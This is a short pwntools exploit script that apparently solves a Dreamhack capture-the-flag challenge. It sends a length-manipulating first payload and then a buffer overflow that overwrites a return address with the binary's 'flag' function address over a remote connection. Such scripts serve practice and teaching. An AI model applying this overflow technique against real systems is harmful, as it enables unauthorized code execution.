from pwn import *

context.log_level="debug"

r = remote("host3.dreamhack.games", 23953)
# p = process("./chall")
elf = ELF("./chall")

flag = elf.symbols['flag']

payload1 = b"cherry" + b"A"*6 + p32(0x100)
payload2 = b"A" * 26 + p64(flag)

r.sendlineafter(b"Menu: ", payload1+payload2)
r.interactive()